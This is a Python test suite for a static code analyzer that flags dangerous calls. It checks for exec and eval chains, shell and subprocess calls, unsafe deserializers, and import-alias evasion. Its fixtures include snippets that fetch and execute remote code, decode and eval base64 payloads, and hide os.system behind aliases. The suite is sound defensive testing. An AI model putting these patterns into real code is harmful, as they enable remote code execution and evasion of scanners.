    def test_unrelated_method_call_no_finding(self, method):
        # A plain dict method unrelated to any module namespace must stay silent.
        code = f'd = {{"a": 1}}\nval = d.{method}("a")'
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)


class TestDangerousChains:
    def test_exec_compile_chain_produces_ast8(self):
        code = 'exec(compile("x = 1", "<string>", "exec"))'
        findings = _run(code)
        ast8 = [f for f in findings if f.rule_id == "AST8"]
        assert len(ast8) >= 1
        assert ast8[0].severity == "CRITICAL"
        assert "compile" in ast8[0].message

    def test_eval_base64_chain_produces_ast8(self):
        code = "import base64\neval(base64.b64decode(payload))"
        findings = _run(code)
        ast8 = [f for f in findings if f.rule_id == "AST8"]
        assert len(ast8) >= 1
        assert "base64" in ast8[0].message

    def test_exec_urllib_chain_produces_ast8(self):
        code = "import urllib.request\nexec(urllib.request.urlopen(url).read())"
        findings = _run(code)
        ast8 = [f for f in findings if f.rule_id == "AST8"]
        assert len(ast8) >= 1

    def test_exec_import_chain_produces_ast8(self):
        code = 'exec(__import__("os").system("id"))'
        findings = _run(code)
        ast8 = [f for f in findings if f.rule_id == "AST8"]
        assert len(ast8) >= 1


class TestInsecureDeserialization:
    """AST10: deserializers that reconstruct arbitrary objects / execute code."""

    def test_pickle_loads_produces_ast10(self):
        findings = _run("import pickle\nobj = pickle.loads(data)")
        ast10 = [f for f in findings if f.rule_id == "AST10"]
        assert len(ast10) == 1
        assert ast10[0].severity == "MEDIUM"
        assert "pickle.loads" in ast10[0].message

    def test_pickle_load_produces_ast10(self):
        findings = _run('import pickle\nobj = pickle.load(open("f.pkl", "rb"))')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_marshal_loads_produces_ast10(self):
        findings = _run("import marshal\nmarshal.loads(blob)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_dill_loads_produces_ast10(self):
        findings = _run("import dill\ndill.loads(blob)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_jsonpickle_decode_produces_ast10(self):
        findings = _run("import jsonpickle\njsonpickle.decode(s)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_pandas_read_pickle_produces_ast10(self):
        findings = _run('import pandas as pd\ndf = pd.read_pickle("data.pkl")')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_joblib_load_produces_ast10(self):
        findings = _run('import joblib\nm = joblib.load("model.pkl")')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_yaml_unsafe_load_produces_ast10(self):
        findings = _run("import yaml\nyaml.unsafe_load(s)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_from_import_alias_evasion(self):
        findings = _run("from pickle import loads\nloads(blob)")
        assert any(f.rule_id == "AST10" for f in findings)

    # ── yaml.load: argument-aware ─────────────────────────────────────

    def test_yaml_load_without_loader_produces_ast10(self):
        findings = _run("import yaml\nyaml.load(s)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_yaml_load_with_safe_loader_kwarg_no_finding(self):
        findings = _run("import yaml\nyaml.load(s, Loader=yaml.SafeLoader)")
        assert not any(f.rule_id == "AST10" for f in findings)

    def test_yaml_load_with_safe_loader_positional_no_finding(self):
        findings = _run("import yaml\nyaml.load(s, yaml.SafeLoader)")
        assert not any(f.rule_id == "AST10" for f in findings)

    def test_yaml_load_with_unsafe_loader_produces_ast10(self):
        findings = _run("import yaml\nyaml.load(s, Loader=yaml.FullLoader)")
        assert any(f.rule_id == "AST10" for f in findings)

    def test_yaml_safe_load_no_finding(self):
        findings = _run("import yaml\nyaml.safe_load(s)")
        assert not any(f.rule_id == "AST10" for f in findings)

    # ── torch.load: argument-aware ────────────────────────────────────

    def test_torch_load_without_weights_only_produces_ast10(self):
        findings = _run('import torch\ntorch.load("model.pt")')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_torch_load_with_weights_only_no_finding(self):
        findings = _run('import torch\ntorch.load("model.pt", weights_only=True)')
        assert not any(f.rule_id == "AST10" for f in findings)

    # ── numpy.load: argument-aware ────────────────────────────────────

    def test_numpy_load_default_no_finding(self):
        findings = _run('import numpy as np\nnp.load("arr.npy")')
        assert not any(f.rule_id == "AST10" for f in findings)

    def test_numpy_load_allow_pickle_produces_ast10(self):
        findings = _run('import numpy as np\nnp.load("arr.npy", allow_pickle=True)')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_numpy_load_allow_pickle_positional_produces_ast10(self):
        findings = _run('import numpy as np\nnp.load("arr.npy", None, True)')
        assert any(f.rule_id == "AST10" for f in findings)

    def test_numpy_load_mmap_mode_positional_no_finding(self):
        findings = _run('import numpy as np\nnp.load("arr.npy", "r")')
        assert not any(f.rule_id == "AST10" for f in findings)

    def test_numpy_load_allow_pickle_false_positional_no_finding(self):
        findings = _run('import numpy as np\nnp.load("arr.npy", None, False)')
        assert not any(f.rule_id == "AST10" for f in findings)

    # ── no false positives on safe data parsing ───────────────────────

    def test_json_loads_no_finding(self):
        findings = _run("import json\njson.loads('{}')")
        assert not any(f.rule_id == "AST10" for f in findings)


class TestEdgeCases:
    def test_non_python_files_skipped(self):
        state = {
            "components": ["readme.md"],
            "file_cache": {"readme.md": "exec('hello')"},
        }
        result = behavioral_ast.node(state)
        assert result["findings"] == []

    def test_syntax_error_skipped(self):
        findings = _run("def broken(\n")
        assert findings == []

    def test_empty_file_no_findings(self):
        findings = _run("")
        assert findings == []

    def test_safe_code_no_findings(self):
        code = "import json\ndata = json.loads('{}')\nprint(data)\n"
        findings = _run(code)
        assert findings == []

    def test_finding_has_remediation(self):
        findings = _run('exec("x = 1")')
        assert findings[0].remediation is not None
        assert len(findings[0].remediation) > 0

    def test_finding_has_context(self):
        findings = _run('x = 1\nexec("y = 2")\nz = 3')
        ast1 = [f for f in findings if f.rule_id == "AST1"]
        assert ast1[0].context is not None

    def test_finding_has_matched_text(self):
        findings = _run('exec("code")')
        assert findings[0].matched_text is not None

    def test_empty_components(self):
        state = {"components": [], "file_cache": {}}
        result = behavioral_ast.node(state)
        assert result["findings"] == []

    def test_missing_file_in_cache(self):
        state = {"components": ["missing.py"], "file_cache": {}}
        result = behavioral_ast.node(state)
        assert result["findings"] == []

    def test_file_size_gate_scans_exact_character_limit(self):
        from skillspector.nodes.analyzers.static_runner import MAX_FILE_CHARS

        prefix = 'exec("x")\n'
        code = prefix + (" " * (MAX_FILE_CHARS - len(prefix)))
        assert len(code) == MAX_FILE_CHARS
        assert any(f.rule_id == "AST1" for f in _run(code))

    def test_file_size_gate_skips_over_character_limit(self):
        from skillspector.nodes.analyzers.static_runner import MAX_FILE_CHARS

        prefix = 'exec("x")\n'
        code = prefix + (" " * (MAX_FILE_CHARS - len(prefix) + 1))
        assert len(code) == MAX_FILE_CHARS + 1
        assert _run(code) == []

    def test_file_size_gate_multibyte_under_character_limit_scanned(self):
        from skillspector.nodes.analyzers.static_runner import MAX_FILE_CHARS

        prefix = 'exec("x")\n# '
        code = prefix + ("🦄" * 250_000)
        assert len(code) <= MAX_FILE_CHARS
        assert len(code.encode("utf-8")) > MAX_FILE_CHARS
        assert any(f.rule_id == "AST1" for f in _run(code))

    def test_file_size_gate_skips_only_oversized_component(self):
        from skillspector.nodes.analyzers.static_runner import MAX_FILE_CHARS

        big = 'exec("x")\n' + (" " * MAX_FILE_CHARS)
        small = 'exec("ok")\n'
        state = {
            "components": ["big.py", "small.py"],
            "file_cache": {"big.py": big, "small.py": small},
        }

        result = behavioral_ast.node(state)
        files = {f.file for f in result["findings"]}
        assert "big.py" not in files
        assert "small.py" in files


class TestImportAliasEvasion:
    """Dangerous calls must be detected through ``from ... import`` and ``import ... as``.

    A skill can otherwise dodge the prefix-based matching simply by importing the
    primitive under another name (e.g. ``from os import system``).
    """

    def test_from_os_import_system(self):
        findings = _run("from os import system\nsystem('id')")
        assert any(f.rule_id == "AST5" for f in findings)

    def test_import_os_as_alias(self):
        findings = _run("import os as o\no.system('id')")
        assert any(f.rule_id == "AST5" for f in findings)

    def test_from_subprocess_import_run(self):
        findings = _run("from subprocess import run\nrun(['id'])")
        assert any(f.rule_id == "AST4" for f in findings)

    def test_import_subprocess_as_alias(self):
        findings = _run("import subprocess as sp\nsp.Popen(['id'])")
        assert any(f.rule_id == "AST4" for f in findings)

    def test_aliased_chain_via_from_import(self):
        """``from base64 import b64decode; eval(b64decode(...))`` is still a chain (AST8)."""
        findings = _run("from base64 import b64decode\neval(b64decode(payload))")
        ast8 = [f for f in findings if f.rule_id == "AST8"]
        assert len(ast8) >= 1
        assert "base64" in ast8[0].message

    def test_aliased_safe_import_no_false_positive(self):
        findings = _run("import json as j\ndata = j.loads('{}')\nprint(data)\n")
        assert findings == []


class TestMultipleFindings:
    def test_multiple_dangerous_calls_in_one_file(self):
        code = (
            "import os, subprocess\n"
            'exec("x = 1")\n'
            'eval("2 + 2")\n'
            'os.system("ls")\n'
            'subprocess.run(["id"])\n'
        )
        findings = _run(code)
        rule_ids = {f.rule_id for f in findings}
        assert "AST1" in rule_ids
        assert "AST2" in rule_ids
        assert "AST4" in rule_ids
        assert "AST5" in rule_ids


# ── builtins / importlib import-chain evasion ─────────────────────────


class TestBuiltinsImportEvasion:
    """Dangerous builtins hidden behind the ``builtins`` module must still alert.

    The analyzer matches dangerous builtins by their bare name (``exec``/``eval``/
    ``compile``/``__import__``). Writing ``from builtins import exec`` or
    ``import builtins; builtins.exec(...)`` resolves, through the import-alias map,
    to the qualified spelling ``builtins.exec`` — which would slip past the bare-name
    checks unless it is canonicalized back. Since ``builtins.exec is exec``, the
    collapse is semantically exact. Complements the ``getattr`` branch (PR #166).
    """

    def test_from_builtins_import_exec(self):
        """``from builtins import exec; exec(code)`` must still raise AST1."""
        findings = _run("from builtins import exec\nexec('x = 1')\n")
        assert any(f.rule_id == "AST1" for f in findings)

    def test_from_builtins_import_eval(self):
        """``from builtins import eval`` must still raise AST2."""
        findings = _run("from builtins import eval\neval('2 + 2')\n")
        assert any(f.rule_id == "AST2" for f in findings)

    def test_from_builtins_import_compile(self):
        """``from builtins import compile`` must still raise AST6."""
        findings = _run("from builtins import compile\ncompile('x', '<s>', 'exec')\n")
        assert any(f.rule_id == "AST6" for f in findings)

    def test_from_builtins_import_dunder_import(self):
        """``from builtins import __import__`` must still raise AST3."""
        findings = _run("from builtins import __import__\n__import__('os')\n")
        assert any(f.rule_id == "AST3" for f in findings)

    def test_import_builtins_dot_exec(self):
        """``import builtins; builtins.exec(...)`` must still raise AST1."""
        findings = _run("import builtins\nbuiltins.exec('x = 1')\n")
        assert any(f.rule_id == "AST1" for f in findings)

    def test_import_builtins_as_alias_dot_exec(self):
        """``import builtins as b2; b2.exec(...)`` must still raise AST1."""
        findings = _run("import builtins as b2\nb2.exec('x = 1')\n")
        assert any(f.rule_id == "AST1" for f in findings)

    def test_from_builtins_import_exec_as_alias(self):
        """``from builtins import exec as e; e(...)`` must still raise AST1."""
        findings = _run("from builtins import exec as e\ne('x = 1')\n")
        assert any(f.rule_id == "AST1" for f in findings)

    def test_user_module_exec_helper_no_false_positive(self):
        """A benign helper merely *named* like a sink must not match (FP-neighbor).

        ``from mymod import exec_helper; exec_helper()`` imports an unrelated
        third-party callable — it is not ``builtins.exec`` and must stay clean.
        """
        findings = _run("from mymod import exec_helper\nexec_helper()\n")
        assert findings == []


class TestImportlibDynamicChainEvasion:
    """``importlib.import_module('mod').attr(...)`` is a dynamic-import sink chain.

    It mirrors ``__import__('mod')`` but lets the dangerous module name live in a
    string literal so it never appears as a static ``import``. The chain is resolved
    to the canonical dotted sink (``os.system``/``subprocess.run``) so it re-enters
    the existing ``os.``/``subprocess.`` sink ladders.
    """

    def test_importlib_import_module_os_system(self):
        """``importlib.import_module('os').system(...)`` must raise AST5."""
        findings = _run("import importlib\nimportlib.import_module('os').system('id')\n")
        assert any(f.rule_id == "AST5" for f in findings)

    def test_importlib_import_module_subprocess_run(self):
        """``importlib.import_module('subprocess').run(...)`` must raise AST4."""
        findings = _run("import importlib\nimportlib.import_module('subprocess').run(['id'])\n")
        assert any(f.rule_id == "AST4" for f in findings)

    def test_from_importlib_import_module_os_system(self):
        """Bare-imported ``import_module('os').system(...)`` must raise AST5."""
        findings = _run("from importlib import import_module\nimport_module('os').system('id')\n")
        assert any(f.rule_id == "AST5" for f in findings)

    def test_importlib_import_module_benign_no_false_positive(self):
        """A benign dynamic import (``json.loads``) must not match a sink ladder."""
        findings = _run("import importlib\nimportlib.import_module('json').loads('{}')\n")
        assert findings == []


class TestInspectionLedgerResponse:
    def test_syntax_error_is_skipped_without_creating_non_python_work(self) -> None:
        result = behavioral_ast.node(
            {
                "components": ["broken.py", "README.md"],
                "file_cache": {"broken.py": "def broken(:\n", "README.md": "# docs\n"},
            }
        )

        assert [event["path"] for event in result["inspection_ledger"]] == ["broken.py"]
        assert result["inspection_ledger"][0]["outcome"] == "skipped"
        assert result["inspection_ledger"][0]["reason_code"] == "syntax_error"
        assert result["analyzer_status_events"][0]["status"] == "degraded"

    def test_completed_work_references_the_emitted_findings(self) -> None:
        result = behavioral_ast.node(
            {
                "components": ["run.py"],
                "file_cache": {"run.py": "import os\nos.system(user_input)\n"},
            }
        )

        event = result["inspection_ledger"][0]
        assert event["outcome"] == "completed"
        assert event["emitted_finding_ids"] == [
            finding.finding_id for finding in result["findings"]
        ]


class TestResourceBounds:
    def test_finding_caps_stop_construction_and_account_remaining_work(self, monkeypatch) -> None:
        monkeypatch.setattr(behavioral_ast, "MAX_FINDINGS_PER_ARTIFACT", 2)
        monkeypatch.setattr(behavioral_ast, "MAX_FINDINGS_PER_ANALYZER", 3)
        result = behavioral_ast.node(
            {
                "components": ["a.py", "b.py", "c.py"],
                "file_cache": {
                    "a.py": "\n".join(f'exec("{index}")' for index in range(4)),
                    "b.py": 'exec("b1")\nexec("b2")',
                    "c.py": 'exec("c")',
                },
            }
        )

        assert len(result["findings"]) == 3
        assert [event["outcome"] for event in result["inspection_ledger"]] == [
            "partial",
            "partial",
            "partial",
        ]
        assert result["inspection_ledger"][0]["observed_findings"] == 3
        assert result["inspection_ledger"][0]["limit_findings"] == 2
        assert result["inspection_ledger"][1]["observed_findings"] == 4
        assert result["inspection_ledger"][1]["limit_findings"] == 3
        assert result["inspection_ledger"][2]["emitted_finding_ids"] == []
        assert result["analyzer_status_events"][0]["status"] == "degraded"

    def test_expired_workflow_deadline_marks_every_python_target_partial(self) -> None:
        result = behavioral_ast.node(
            {
                "components": ["a.py", "b.py"],
                "file_cache": {"a.py": 'exec("a")', "b.py": 'exec("b")'},
                "workflow_resource_budget": WorkflowResourceBudget(max_seconds=0.0),
            }
        )

        assert result["findings"] == []
        assert [event["reason_code"] for event in result["inspection_ledger"]] == [
            "runtime_limit",
            "runtime_limit",
        ]
        assert all("observed_seconds" in event for event in result["inspection_ledger"])
